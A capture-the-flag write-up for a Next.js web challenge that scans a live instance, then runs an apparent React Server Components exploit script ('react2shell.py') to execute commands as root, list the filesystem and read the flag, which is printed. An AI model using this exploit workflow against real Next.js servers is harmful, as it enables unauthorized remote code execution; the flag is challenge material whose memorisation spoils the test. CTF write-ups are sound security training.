# Talk to me babe

## Category

Web

## Summary

The live challenge gateway is:

```bash
https://challenges.cncc-2026.xyz/25
```

After refreshing the CTFd API token, the gateway returned a live challenge
instance:

```bash
curl https://challenges.cncc-2026.xyz/25 -H "Authorization: $(cat token)"
```

```text
Your challenge URL is:

http://54.169.143.135:5519
```

The app is a Next.js App Router site. Its HTML contains `__next_f`, and the
server returns `X-Powered-By: Next.js`, so the React Server Components exploit
in `react2shell.py` gives command execution as root.

## Current Evidence

The old raw target from previous recon is still unrelated to the current live
instance:

```text
18.138.199.71:80   open    openresty / Nginx Proxy Manager default page
18.138.199.71:81   open    Nginx Proxy Manager API 2.15.1
18.138.199.71:3005 filtered
18.138.199.71:8000 closed
```

The default NPM page appears for guessed hostnames, so direct raw-IP access does
not expose the current challenge app.

The live instance scan showed:

```text
54.169.143.135:5519 open unknown / Next.js HTTP app
```

## Solver

Get the instance URL:

```bash
curl -sS https://challenges.cncc-2026.xyz/25 -H "Authorization: $(cat token)"
```

Verify RCE:

```bash
python3 Web/Chall/TaklTOme/react2shell.py \
  -u http://54.169.143.135:5519 \
  -c 'id' \
  -v
```

Locate the flag file:

```bash
python3 Web/Chall/TaklTOme/react2shell.py \
  -u http://54.169.143.135:5519 \
  -c 'pwd; whoami; ls -la /; true' \
  -v
```

The root directory contains:

```text
/.flag-d338ff60c6c3ec01530f3c0a267ea6f9.txt
```

Read it:

```bash
python3 Web/Chall/TaklTOme/react2shell.py \
  -u http://54.169.143.135:5519 \
  -c 'cat /.flag-d338ff60c6c3ec01530f3c0a267ea6f9.txt' \
  -v
```

## Flag

```text
MPTC{N0_talk_to_me_you_read_my_m1nd_77b794d259}
```
